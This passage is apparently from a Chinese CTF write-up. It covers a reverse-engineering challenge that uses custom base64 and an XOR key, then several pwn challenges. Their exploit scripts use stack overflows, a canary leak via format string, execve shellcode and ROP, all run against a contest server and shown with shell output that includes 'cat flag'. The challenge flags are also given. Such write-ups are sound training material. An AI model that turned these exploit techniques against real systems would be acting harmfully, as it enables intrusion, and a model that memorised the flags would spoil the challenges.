.text:0000000000401296                 mov     [rbp-18h], rax
.text:000000000040129A                 mov     rdi, [rbp-10h]
.text:000000000040129E                 mov     rsi, [rbp-18h]
.text:00000000004012A2                 call    _sub_645
.text:00000000004012A7                 mov     [rbp-20h], rax
.text:00000000004012AB                 cmp     qword ptr [rbp-20h], 0
.text:00000000004012B0                 jnz     loc_4012C2
.text:00000000004012B6                 mov     dword ptr [rbp-4], 0
.text:00000000004012BD                 jmp     loc_401398
.text:00000000004012C2 ; ---------------------------------------------------------------------------
.text:00000000004012C2
.text:00000000004012C2 loc_4012C2:                             ; CODE XREF: .text:00000000004012B0↑j
.text:00000000004012C2                 mov     rdi, [rbp-20h]
.text:00000000004012C6                 call    _sub_644
.text:00000000004012CB                 mov     rdi, [rbp-20h]
.text:00000000004012CF                 call    _strlen
.text:00000000004012D4                 mov     [rbp-28h], rax
.text:00000000004012D8                 cmp     qword ptr [rbp-28h], 34h ; '4'
.text:00000000004012DD                 jz      loc_4012F8
.text:00000000004012E3                 mov     rdi, [rbp-20h]
.text:00000000004012E7                 call    _free
.text:00000000004012EC                 mov     dword ptr [rbp-4], 0
.text:00000000004012F3                 jmp     loc_401398
.text:00000000004012F8 ; ---------------------------------------------------------------------------
.text:00000000004012F8
.text:00000000004012F8 loc_4012F8:                             ; CODE XREF: .text:00000000004012DD↑j
.text:00000000004012F8                 mov     rdi, [rbp-28h]
.text:00000000004012FC                 call    _malloc
.text:0000000000401301                 mov     [rbp-30h], rax
.text:0000000000401305                 cmp     qword ptr [rbp-30h], 0
.text:000000000040130A                 jnz     loc_401325
.text:0000000000401310                 mov     rdi, [rbp-20h]
.text:0000000000401314                 call    _free
.text:0000000000401319                 mov     dword ptr [rbp-4], 0
.text:0000000000401320                 jmp     loc_401398
.text:0000000000401325 ; ---------------------------------------------------------------------------
.text:0000000000401325
.text:0000000000401325 loc_401325:                             ; CODE XREF: .text:000000000040130A↑j
.text:0000000000401325                 mov     rdi, [rbp-30h]
.text:0000000000401329                 mov     rsi, [rbp-20h]
.text:000000000040132D                 mov     rdx, [rbp-28h]
.text:0000000000401331                 call    _memcpy
.text:0000000000401336                 mov     rdi, [rbp-30h]
.text:000000000040133A                 mov     rsi, [rbp-28h]
.text:000000000040133E                 mov     rdx, offset _sub_648_key ; "MONEY_COME"
.text:0000000000401348                 mov     ecx, 0Ah
.text:000000000040134D                 mov     [rbp-40h], rax
.text:0000000000401351                 call    _sub_646
.text:0000000000401356                 mov     rdi, [rbp-30h]
.text:000000000040135A                 mov     rsi, offset _sub_648_cipher
.text:0000000000401364                 mov     edx, 34h ; '4'
.text:0000000000401369                 call    _memcmp
.text:000000000040136E                 cmp     eax, 0
.text:0000000000401371                 setz    r8b
.text:0000000000401375                 and     r8b, 1
.text:0000000000401379                 movzx   eax, r8b
.text:000000000040137D                 mov     [rbp-34h], eax
.text:0000000000401380                 mov     rdi, [rbp-30h]
.text:0000000000401384                 call    _free
.text:0000000000401389                 mov     rdi, [rbp-20h]
.text:000000000040138D                 call    _free
.text:0000000000401392                 mov     eax, [rbp-34h]
.text:0000000000401395                 mov     [rbp-4], eax
.text:0000000000401398
.text:0000000000401398 loc_401398:                             ; CODE XREF: .text:00000000004012BD↑j
.text:0000000000401398                                         ; .text:00000000004012F3↑j ...
.text:0000000000401398                 mov     eax, [rbp-4]
.text:000000000040139B                 add     rsp, 40h
.text:000000000040139F                 pop     rbp
.text:00000000004013A0                 retn
.text:00000000004013A0 ; } // starts at 401270
```

**分析**

- ```assembly
  ...
  .text:000000000040127C                 jz      near ptr loc_401288+1
  .text:0000000000401282                 jnz     near ptr loc_401288+1
  ...
  .text:0000000000401288                 call    near ptr 0FFFFFFFF90D0A31Dh
  ...
  ```

  这很明显在乱跳

- 把这三含`D`掉之后会发现`.text:0000000000401270 _sub_648:`还是红的，不过没有关系，我们可以猜测到`s`被传送到的是`.text:000000000040128D sub_40128D`

##### 2. 解花

如上分析所示

##### 3. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char s[268]; // [rsp+10h] [rbp-110h] BYREF
  int v5; // [rsp+11Ch] [rbp-4h]

  v5 = 0;
  puts("input flag:");
  if ( !fgets(s, 256, stdin) )
    return 0;
  s[strcspn(s, "\r\n")] = 0;
  if ( (unsigned int)sub_648(s) )
    puts("Correct!");
  else
    puts("Wrong!");
  return 0;
}
```

```c
// positive sp value has been detected, the output may be wrong!
__int64 __fastcall sub_401291(const char *a1)
{
  __int64 v1; // rbp
  void *v2; // rax
  __int64 v3; // rdi
  __int64 v4; // rsi

  *(_QWORD *)(v1 - 24) = strlen(a1);
  *(_QWORD *)(v1 - 32) = ((__int64 (__fastcall *)(_QWORD, _QWORD))sub_645)(*(_QWORD *)(v1 - 16), *(_QWORD *)(v1 - 24));
  if ( *(_QWORD *)(v1 - 32) )
  {
    ((void (__fastcall *)(_QWORD))sub_644)(*(_QWORD *)(v1 - 32));
    *(_QWORD *)(v1 - 40) = strlen(*(const char **)(v1 - 32));
    if ( *(_QWORD *)(v1 - 40) == 52 && (*(_QWORD *)(v1 - 48) = malloc(*(_QWORD *)(v1 - 40))) != 0 )
    {
      v2 = memcpy(*(void **)(v1 - 48), *(const void **)(v1 - 32), *(_QWORD *)(v1 - 40));
      v3 = *(_QWORD *)(v1 - 48);
      v4 = *(_QWORD *)(v1 - 40);
      *(_QWORD *)(v1 - 64) = v2;
      ((void (__fastcall *)(__int64, __int64, const char *, __int64))sub_646)(v3, v4, "MONEY_COME", 10);
      *(_DWORD *)(v1 - 52) = memcmp(*(const void **)(v1 - 48), &sub_648_cipher, 0x34u) == 0;
      free(*(void **)(v1 - 48));
      free(*(void **)(v1 - 32));
      *(_DWORD *)(v1 - 4) = *(_DWORD *)(v1 - 52);
    }
    else
    {
      free(*(void **)(v1 - 32));
      *(_DWORD *)(v1 - 4) = 0;
    }
  }
  else
  {
    *(_DWORD *)(v1 - 4) = 0;
  }
  return *(unsigned int *)(v1 - 4);
}
```

```c
_BYTE *__fastcall sub_645(__int64 a1, unsigned __int64 a2)
{
  __int64 v2; // rsi
  __int64 v3; // rdx
  __int64 v4; // rdx
  char v6; // [rsp+0h] [rbp-50h]
  char v7; // [rsp+4h] [rbp-4Ch]
  unsigned __int64 v8; // [rsp+8h] [rbp-48h]
  unsigned int v9; // [rsp+14h] [rbp-3Ch]
  unsigned __int64 i; // [rsp+18h] [rbp-38h]
  __int64 v11; // [rsp+20h] [rbp-30h]
  __int64 v12; // [rsp+20h] [rbp-30h]
  __int64 v13; // [rsp+20h] [rbp-30h]
  _BYTE *v14; // [rsp+28h] [rbp-28h]

  v14 = malloc(4 * ((a2 + 2) / 3) + 1);
  if ( !v14 )
    return 0;
  v11 = 0;
  for ( i = 0; i < a2; i += 3LL )
  {
    v8 = a2 - i;
    v9 = *(unsigned __int8 *)(a1 + i) << 16;
    if ( a2 - i > 1 )
      v9 |= *(unsigned __int8 *)(a1 + i + 1) << 8;
    if ( v8 > 2 )
      v9 |= *(unsigned __int8 *)(a1 + i + 2);
    v14[v11] = sub_645_tbl[(v9 >> 18) & 0x3F];
    v2 = v11 + 1;
    v12 = v11 + 2;
    v14[v2] = sub_645_tbl[(v9 >> 12) & 0x3F];
    if ( v8 <= 1 )
      v7 = 61;
    else
      v7 = sub_645_tbl[(v9 >> 6) & 0x3F];
    v3 = v12;
    v13 = v12 + 1;
    v14[v3] = v7;
    if ( v8 <= 2 )
      v6 = 61;
    else
      v6 = sub_645_tbl[v9 & 0x3F];
    v4 = v13;
    v11 = v13 + 1;
    v14[v4] = v6;
  }
  v14[v11] = 0;
  return v14;
}
```

```c
__int64 __fastcall sub_644(__int64 a1)
{
  __int64 result; // rax
  char *v2; // [rsp+10h] [rbp-20h]
  char v3; // [rsp+1Fh] [rbp-11h]
  __int64 i; // [rsp+20h] [rbp-10h]

  for ( i = 0; ; ++i )
  {
    result = a1;
    if ( !*(_BYTE *)(a1 + i) )
      break;
    v3 = *(_BYTE *)(a1 + i);
    if ( v3 != 61 )
    {
      v2 = strchr("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/", v3);
      if ( v2 )
        *(_BYTE *)(a1 + i) = sub_643[v2 - "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"];
    }
  }
  return result;
}
```

```c
unsigned __int64 __fastcall sub_646(__int64 a1, unsigned __int64 a2, __int64 a3, unsigned __int64 a4)
{
  unsigned __int64 result; // rax
  unsigned __int64 i; // [rsp+8h] [rbp-28h]

  for ( i = 0; ; ++i )
  {
    result = i;
    if ( i >= a2 )
      break;
    *(_BYTE *)(a1 + i) ^= *(_BYTE *)(a3 + i % a4);
  }
  return result;
}
```

##### 4. 数据搜集

```assembly
.rodata:0000000000402030 _sub_648_key    db 'MONEY_COME',0       ; DATA XREF: sub_401291+AD↑o
.rodata:000000000040203B                 align 20h
.rodata:0000000000402040 _sub_648_cipher db  1Ah                 ; DATA XREF: sub_401291+C9↑o
.rodata:0000000000402041                 db  25h ; %
.rodata:0000000000402042                 db  3Bh ; ;
.rodata:0000000000402043                 db  20h
.rodata:0000000000402044                 db  0Eh
.rodata:0000000000402045                 db  6Ch ; l
.rodata:0000000000402046                 db  33h ; 3
.rodata:0000000000402047                 db  3Bh ; ;
.rodata:0000000000402048                 db    6
.rodata:0000000000402049                 db    4
.rodata:000000000040204A                 db    6
.rodata:000000000040204B                 db  26h ; &
.rodata:000000000040204C                 db  18h
.rodata:000000000040204D                 db  32h ; 2
.rodata:000000000040204E                 db  3Dh ; =
.rodata:000000000040204F                 db  2Bh ; +
.rodata:0000000000402050                 db    8
.rodata:0000000000402051                 db  0Eh
.rodata:0000000000402052                 db    7
.rodata:0000000000402053                 db  31h ; 1
.rodata:0000000000402054                 db    6
.rodata:0000000000402055                 db  0Bh
.rodata:0000000000402056                 db  1Ch
.rodata:0000000000402057                 db  33h ; 3
.rodata:0000000000402058                 db  13h
.rodata:0000000000402059                 db  38h ; 8
.rodata:000000000040205A                 db  11h
.rodata:000000000040205B                 db  39h ; 9
.rodata:000000000040205C                 db    1
.rodata:000000000040205D                 db    1
.rodata:000000000040205E                 db  1Eh
.rodata:000000000040205F                 db  26h ; &
.rodata:0000000000402060                 db    5
.rodata:0000000000402061                 db    4
.rodata:0000000000402062                 db  16h
.rodata:0000000000402063                 db  38h ; 8
.rodata:0000000000402064                 db    9
.rodata:0000000000402065                 db  0Eh
.rodata:0000000000402066                 db  1Fh
.rodata:0000000000402067                 db  32h ; 2
.rodata:0000000000402068                 db  1Ah
.rodata:0000000000402069                 db  1Eh
.rodata:000000000040206A                 db    5
.rodata:000000000040206B                 db  2Fh ; /
.rodata:000000000040206C                 db  12h
.rodata:000000000040206D                 db  6Dh ; m
.rodata:000000000040206E                 db  0Dh
.rodata:000000000040206F                 db  3Bh ; ;
.rodata:0000000000402070                 db  1Ah
.rodata:0000000000402071                 db    0
.rodata:0000000000402072                 db  7Dh ; }
.rodata:0000000000402073                 db  72h ; r
.rodata:0000000000402074                 db    0
.rodata:0000000000402075                 db    0
.rodata:0000000000402076                 db    0
.rodata:0000000000402077                 db    0
.rodata:0000000000402078 _sub_648_cipher_len db  34h ; 4
.rodata:0000000000402079                 db    0
.rodata:000000000040207A                 db    0
.rodata:000000000040207B                 db    0
.rodata:000000000040207C                 db    0
.rodata:000000000040207D                 db    0
.rodata:000000000040207E                 db    0
.rodata:000000000040207F                 db    0
.rodata:0000000000402080 ; char sub_645_tbl[]
.rodata:0000000000402080 _sub_645_tbl    db 41h                  ; DATA XREF: _sub_645+EE↑r
.rodata:0000000000402080                                         ; _sub_645+11B↑r ...
.rodata:0000000000402081 aBcdefghijklmno db 'BCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/',0
.rodata:00000000004020C1                 align 10h
.rodata:00000000004020D0 ; const char sub_642[]
.rodata:00000000004020D0 _sub_642        db 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/',0
.rodata:00000000004020D0                                         ; DATA XREF: _sub_644+4A↑o
.rodata:00000000004020D0                                         ; _sub_644+71↑o
.rodata:0000000000402111                 align 20h
.rodata:0000000000402120 ; char sub_643[]
.rodata:0000000000402120 _sub_643        db 5Ah                  ; DATA XREF: _sub_644+86↑r
.rodata:0000000000402121 aYxabcdefghijkl db 'YXABCDEFGHIJKLMNOPQRSTUVWzyxabcdefghijklmnopqrstuvw0123456789+/',0
```

##### 5. 编写脚本

```python
import base64

# cipher 52字节（sub_648_cipher）
cipher = bytes.fromhex(
    "1a253b200e6c333b0604062618323d2b080e0731"
    "060b1c331338113901011e2605041638090e1f32"
    "1a1e052f126d0d3b1a007d72"
)

# 自定义替换表（sub_643）
sub_643 = b"ZYXABCDEFGHIJKLMNOPQRSTUVWzyxabcdefghijklmnopqrstuvw0123456789+/"

# 标准 Base64 字母表
STD_B64 = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

# XOR 密钥
key = b"MONEY_COME"

# 1. 逆 XOR 得到 transformed_str
transformed = bytes([c ^ key[i % len(key)] for i, c in enumerate(cipher)])

# 2. 逆字符替换：还原标准 Base64 串
b64_chars = []
for d in transformed:
    if d == ord("="):
        b64_chars.append(ord("="))
    else:
        j = sub_643.index(d)
        b64_chars.append(STD_B64[j])
b64_str = bytes(b64_chars)

# 3. 标准 Base64 解码得到 flag
flag = base64.b64decode(b64_str).decode()
print(flag)
```

```shell
flag{043ec804304e22528ee44c053e3f7d0d}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{043ec804304e22528ee44c053e3f7d0d}
```



## Pwn



### AAAA文件读取系统

#### 题目介绍

> 这是个能够读取文件的程序，来看看有没有你想要的文件吧o(*￣▽￣*)ブ。

---

#### 题目介绍

##### 1. 查看源码

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  vuln();
}
```

```c
void __noreturn vuln()
{
  pthread_t newthread; // [rsp+8h] [rbp-8h] BYREF

  puts(&s);
  puts(&byte_402030);
  system("ls");
  while ( 1 )
  {
    puts(&byte_402060);
    __isoc99_scanf(&unk_402091, file);
    if ( !strcmp(file, v1) )
      puts(&byte_402098);
    else
      pthread_create(&newthread, 0, cat, 0);
  }
}
```

##### 2. 具体攻击

```shell
cat /flag
```

```shell
xswctf{6b292eea3312}
```

---

#### 题目答案

##### Flag

```flag
xswctf{6b292eea3312}
```



### ezzzzzz_overflow

#### 题目介绍

> pwn手的hello world（第一关），来感受下控制程序和利用后门的快乐吧。

---

#### 解题过程

##### 1. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  vuln();
  return 0;
}
```

```c
__int64 vuln()
{
  char v1[32]; // [rsp+0h] [rbp-20h] BYREF

  puts("what 's you name?");
  __isoc99_scanf("%s", v1);
  printf("\nhello,%s!,enjoy your pwn time!\n", v1);
  return 0;
}
```

**分析**

- 栈溢出

##### 2. 查找后门

```assembly
.text:00000000004011B6                 public backdoor
.text:00000000004011B6 backdoor        proc near
.text:00000000004011B6 ; __unwind {
.text:00000000004011B6                 endbr64
.text:00000000004011BA                 push    rbp
.text:00000000004011BB                 mov     rbp, rsp
.text:00000000004011BE                 pop     rdx
.text:00000000004011BF                 lea     rax, command    ; "/bin/sh"
.text:00000000004011C6                 mov     rdi, rax        ; command
.text:00000000004011C9                 call    _system
.text:00000000004011CE                 nop
.text:00000000004011CF                 pop     rbp
.text:00000000004011D0                 retn
```

##### 3. 编写脚本

```python
from pwn import *

r = remote("115.231.235.113", 30180)

payload = cyclic(0x20)
payload += p64(0xdeadbeef)
payload += p64(0x4011B6)
r.sendline(payload)

r.interactive()
```

```shell
[*] Switching to interactive mode
what 's you name?

hello,aaaabaaacaaadaaaeaaafaaagaaahaaaﾭ�!,enjoy your pwn time!
ls
bin
dev
flag
lib
lib64
pwn
cat flag
xswctf{d4fc721ab45b}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
xswctf{d4fc721ab45b}
```

---

#### 漏洞原理

栈溢出

---

#### 漏洞修复

严格控制读取长度，或改用`sizeof(buf)`，或改用`fgets`等边界明晰的输入函数



### PWN_CTF

#### 题目介绍

> CTF？Crazy Thursday Festival！

---

#### 解题过程

##### 1.查看保护

```shell
checksec pwn
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/PWN_CTF/pwn'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

**分析**

- 保护全开
- 这题重点还是Canary

##### 2. 查看汇编

有一处花指令

##### 3. 解花

太简单了此处省略

##### 4. 查看源码

```c
int __fastcall sub_181A()
{
  __int64 v0; // rbp

  init();
  *(_QWORD *)(v0 - 8) = getshell;
  puts("Hey,Welcome to the road of Pwn");
  puts("To ensure you have the ability to go on,");
  puts("There are 3 challenge waitting for you.");
  puts("Please finish all of them in 30 seconds");
  printf("and tell you a secret %p\n", *(const void **)(v0 - 8));
  puts("Good Luck!");
  alarm(0x42u);
  challenge1();
  challenge2();
  puts("It shows: 0!!!");
  puts("Where is your 50 yuan?!");
  return puts("Finally, you are fainted from hunger");
}
```

```c
unsigned __int64 challenge1()
{
  char v1; // [rsp+Fh] [rbp-31h]
  int v2; // [rsp+10h] [rbp-30h]
  int i; // [rsp+14h] [rbp-2Ch]
  unsigned int seed; // [rsp+20h] [rbp-20h]
  int v5; // [rsp+24h] [rbp-1Ch]
  int v6; // [rsp+28h] [rbp-18h]
  int v7; // [rsp+2Ch] [rbp-14h]
  char buf[8]; // [rsp+30h] [rbp-10h] BYREF
  unsigned __int64 v9; // [rsp+38h] [rbp-8h]

  v9 = __readfsqword(0x28u);
  v2 = 0;
  v7 = 791293227;
  puts("Here is your first challenge");
  puts("50 easy math question");
  srand(seed);
  for ( i = 1; i <= 50; ++i )
  {
    v5 = rand() % 600;
    v6 = rand() % 600 + 10;
    v1 = buf[rand() % 4 - 4];
    if ( v1 == 47 )
    {
      v2 = v5 / v6;
    }
    else if ( v1 <= 47 )
    {
      if ( v1 == 45 )
      {
        v2 = v5 - v6;
      }
      else if ( v1 <= 45 )
      {
        if ( v1 == 42 )
        {
          v2 = v6 * v5;
        }
        else if ( v1 == 43 )
        {
          v2 = v5 + v6;
        }
      }
    }
    printf("num1:%d,num2:%d\n", v5, v6);
    printf("operator:%c\n", (unsigned int)v1);
    printf("Your answer is: ");
    read(0, buf, 8u);
    if ( (unsigned int)strtol(buf, 0, 10) != v2 )
    {
      puts("Huh?That's what You get?");
      exit(0);
    }
    puts("Right!Next one");
    printf("%d Left\n", 50 - i);
    sleep(0);
  }
  puts("Great Job!");
  return __readfsqword(0x28u) ^ v9;
}
```

**分析**

- challenge1
- 纯练习写脚本做计算

```c
unsigned __int64 challenge2()
{
  __int64 v1; // [rsp+0h] [rbp-80h] BYREF
  __int64 v2; // [rsp+8h] [rbp-78h] BYREF
  _QWORD s[13]; // [rsp+10h] [rbp-70h] BYREF
  unsigned __int64 v4; // [rsp+78h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  memset(s, 0, 0x50u);
  puts("Here is your Second challenge");
  puts("You are very hugry now");
  puts(
    "Someone comes and says : \n"
    "'Today is CTF(Crazy Thursday Festival),tell me a secret about stack.Then I will v you 50 yuan'");
  puts("Your answer: ");
  __isoc99_scanf("%lld", &v1);
  puts("Someone : 'I don't like this one.Have any else?'");
  puts("Your answer: ");
  __isoc99_scanf("%lld", &v2);
  if ( v1 > 2 )
    exit(0);
  s[v1] = v2;
  puts("Someone : 'OK, I give you what you deserve");
  puts("Then you go into the KFC");
  puts("You look up your wechat wallet");
  if ( s[12] == 1 )
    challenge3();
  return __readfsqword(0x28u) ^ v4;
}
```

**分析**

- challenge2

- 负数绕过

- 这里需要一点调试，或者直接算也是没有问题的

  ```shell
  mov qword ptr [rbp + rax*8 - 0x70], rdx
  
  8 * x ≡ 96 mod 2 ** 64
  x ≡ 12 mod 2 ** 61
  x = 12 - 2 ** 61 = -2305843009213693940
  ```

  

```c
unsigned __int64 challenge3()
{
  int i; // [rsp+Ch] [rbp-94h]
  char buf[136]; // [rsp+10h] [rbp-90h] BYREF
  unsigned __int64 v3; // [rsp+98h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  puts("It shows: 50!!!");
  puts("staff : 'what is your payment password?'");
  puts("Your answer: ");
  read(0, buf, 0x150u);
  printf(buf);
  puts("staff : 'Thank you! Just wait a minute'\n");
  for ( i = 0; i <= 2; ++i )
    puts("...");
  sleep(1u);
  puts("10 minutes after\n");
  puts("staff: 'Because many fans of Genshin Impact from the Pizza Hut also ordered dishes here.'\n");
  puts("       'We need you to show your Pick-up-Code'\n");
  puts("Your answer: ");
  read(0, buf, 0x150u);
  puts("one of fans: 'Someone steals my food! My friends ,help me to find out who it is!'\n");
  puts("Quickly, you are surrounded.\n");
  FLAG = 1;
  return __readfsqword(0x28u) ^ v3;
}
```

**分析**

- 这里有一个fmt可以用来泄露canary
- 然后还有一个栈溢出可以用来ret2backdoor

##### 5. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("115.231.235.113", 30186)
# r = process(["./pwn"])

# gdb.attach(r, """
# b *$rebase(0x173B)
# """)

r.recvuntil(b"secret ")
backdoor = int(r.recvline().decode().strip(), 16)
print("backdoor", hex(backdoor))

for i in range(50):
    r.recvuntil(b"num1:")
    num1 = r.recvuntil(b",").decode().strip().replace(",", "")

    r.recvuntil(b"num2:")
    num2 = r.recvline().decode().strip()

    r.recvuntil(b"operator:")
    operation = r.recvline().decode().strip()

    result = str(int(eval(num1 + operation + num2)))
    r.sendlineafter(b"Your answer is: ", result.encode())

    print(f"[{i + 1}] {num1} {operation} {num2} = {result}")

    sleep(0)

payload = b"-2305843009213693940"
r.sendlineafter(b"Your answer: ", payload)

sleep(1)

payload = b"1"
r.sendlineafter(b"Your answer: ", payload)

sleep(1)

payload = b"|%25$p"
r.sendlineafter(b"Your answer: ", payload)

r.recvuntil(b"|")
canary = int(r.recvline().decode().strip(), 16)
print("canary", hex(canary))

payload = cyclic(136)
payload += p64(canary)
payload += p64(0xdeadbeef)
payload += p64(backdoor)
r.sendlineafter(b"Your answer: ", payload)

r.interactive()
r.close()
```

```shell
[+] Opening connection to 115.231.235.113 on port 30186: Done
backdoor 0x638d509ef330
[1] 583 - 296 = 287
[2] 115 / 603 = 0
[3] 586 - 502 = 84
[4] 421 / 372 = 1
[5] 290 / 269 = 1
[6] 526 * 550 = 289300
[7] 172 / 146 = 1
[8] 368 - 577 = -209
[9] 182 * 540 = 98280
[10] 523 / 77 = 6
[11] 329 * 412 = 135548
[12] 258 / 279 = 0
[13] 193 / 266 = 0
[14] 442 - 439 = 3
[15] 21 + 129 = 150
[16] 337 + 408 = 745
[17] 515 - 580 = -65
[18] 526 + 101 = 627
[19] 356 * 283 = 100748
[20] 170 - 206 = -36
[21] 105 + 535 = 640
[22] 327 - 546 = -219
[23] 46 - 139 = -93
[24] 257 / 334 = 0
[25] 582 * 355 = 206610
[26] 567 + 444 = 1011
[27] 243 / 360 = 0
[28] 408 * 286 = 116688
[29] 188 / 394 = 0
[30] 251 / 564 = 0
[31] 132 + 70 = 202
[32] 168 + 149 = 317
[33] 226 * 196 = 44296
[34] 539 * 205 = 110495
[35] 434 / 188 = 2
[36] 201 * 507 = 101907
[37] 117 + 502 = 619
[38] 356 + 311 = 667
[39] 86 - 251 = -165
[40] 89 / 254 = 0
[41] 40 / 139 = 0
[42] 517 / 307 = 1
[43] 81 - 285 = -204
[44] 127 + 577 = 704
[45] 497 * 163 = 81011
[46] 365 / 116 = 3
[47] 419 + 234 = 653
[48] 471 - 342 = 129
[49] 303 * 429 = 129987
[50] 168 / 518 = 0
canary 0x57e5bb2b81a89c00
[*] Switching to interactive mode

one of fans: 'Someone steals my food! My friends ,help me to find out who it is!'

Quickly, you are surrounded.

But not you!
You get the food!
Great Job!You finish all challenges!
ls
CTF
bin
dev
flag
lib
lib32
lib64
libx32
usr
cat flag
flag{114514_V_me_F1fty_7d2a9c1e4b}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{114514_V_me_F1fty_7d2a9c1e4b}
```



### StackOverFlow

#### 题目介绍

> 签到题

---

#### 解题过程

##### 1. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  if ( count != 1 )
    shell();
  return 0;
}
```

```c
__int64 shell()
{
  _BYTE v1[48]; // [rsp+0h] [rbp-30h] BYREF

  ++count;
  return gets(v1);
}
```

**分析**

- 无backdoor
- 无libc
- 无puts等
- 猜测shellcode

##### 2. 编写脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
context.log_level = "debug"

r = remote("115.231.235.113", 30248)
# r = process(["./pwn"])

# execve("/bin/sh", NULL, NULL)
shellcode = asm(f'''
    xor rsi, rsi          # rsi = 0, argv = NULL
    mov rbx, {hex(u64(b'/bin/sh\x00'))}   # rbx = "/bin/sh" (null-terminated)
    push rbx              # 字符串入栈
    mov rdi, rsp          # rdi 指向 "/bin/sh"
    xor rdx, rdx          # rdx = 0, envp = NULL
    push 59
    pop rax               # rax = 59, execve
    syscall
''')

jump_rax_elf_addr = 0x400485
padding = 0x30 + 0x8

payload = shellcode.ljust(padding, b'a') + p64(jump_rax_elf_addr)

r.sendline(payload)

r.interactive()
r.close()
```

```shell
flag{db53a048ed93ced64f1b819e9b08d280}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
flag{db53a048ed93ced64f1b819e9b08d280}
```



### shellcode

#### 题目介绍

> 写出你的shellcode吧，可能需要去了解下汇编语言

---

#### 解题过程

##### 1. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  init(argc, argv, envp);
  vuln();
  return 0;
}
```

```c
void vuln()
{
  _BYTE buf[312]; // [rsp+0h] [rbp-140h] BYREF
  unsigned __int64 v1; // [rsp+138h] [rbp-8h]

  v1 = __readfsqword(0x28u);
  puts(&s);
  read(0, buf, 0x12Cu);
  __asm { jmp     rsi }
}
```

**分析**

- shellcode我们用内置的

##### 2. 编写脚本

```python
from pwn import *
context.os = "linux"
context.arch = "amd64"
context.log_level = "debug"

r = remote("115.231.235.113", 30273)
# r = process("./pwn")

shellcode = asm(shellcraft.sh())
payload = shellcode

r.send(payload)
r.interactive()
r.close()
```

```shell
xswctf{9532c0e1ddb3}
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
xswctf{9532c0e1ddb3}
```



### baby_rop

#### 题目介绍

> 入门版 ROP。

---

#### 解题过程

##### 1. 查看保护

```shell
checksec pwn
```

```shell
[*] '/home/kali/Desktop/ctf/pwn/baby_rop/pwn'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

**分析**

- 保护全无

##### 2. 查看源码

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  _BYTE buf[40]; // [rsp+0h] [rbp-30h] BYREF
  __int64 v5; // [rsp+28h] [rbp-8h]

  v5 = seccomp_init(0, argv, envp);
  if ( !v5 )
    exit(1);
  if ( (unsigned int)seccomp_rule_add(v5, 2147418112, 2, 0)
    || (unsigned int)seccomp_rule_add(v5, 2147418112, 0, 0)
    || (unsigned int)seccomp_rule_add(v5, 2147418112, 1, 0) )
  {
    seccomp_release(v5);
    exit(1);
  }
  if ( (unsigned int)seccomp_load(v5) )
    exit(1);
  write(1, "input something: ", 0x11u);
  read(0, buf, 0x100u);
  return 0;
}
```

**分析**

- 沙箱
- 栈溢出
- 这个 read() 看起来是无法二次利用的，所以我们用一次就得跑路

##### 3. 查看沙箱

```shell
seccomp-tools dump ./pwn
```

```shell
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x00 0x07 0xc000003e  if (A != ARCH_X86_64) goto 0009
 0002: 0x20 0x00 0x00 0x00000000  A = sys_number
 0003: 0x35 0x00 0x01 0x40000000  if (A < 0x40000000) goto 0005
 0004: 0x15 0x00 0x04 0xffffffff  if (A != 0xffffffff) goto 0009
 0005: 0x15 0x02 0x00 0x00000000  if (A == read) goto 0008
 0006: 0x15 0x01 0x00 0x00000001  if (A == write) goto 0008
 0007: 0x15 0x00 0x01 0x00000002  if (A != open) goto 0009
 0008: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0009: 0x06 0x00 0x00 0x00000000  return KILL
```

**分析**

- read
- write
- open

##### 4. 数据搜集

```shell
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/baby_rop]
└─$ ropper -f pwn --search "pop rax"      
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rax

[INFO] File: pwn
0x0000000000401213: pop rax; syscall; 
0x0000000000401213: pop rax; syscall; ret; 

                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/baby_rop]
└─$ ropper -f pwn --search "pop rdi; ret;"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rdi; ret;

[INFO] File: pwn
0x0000000000401207: pop rdi; ret; 

                                                                                                                                                    
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/baby_rop]
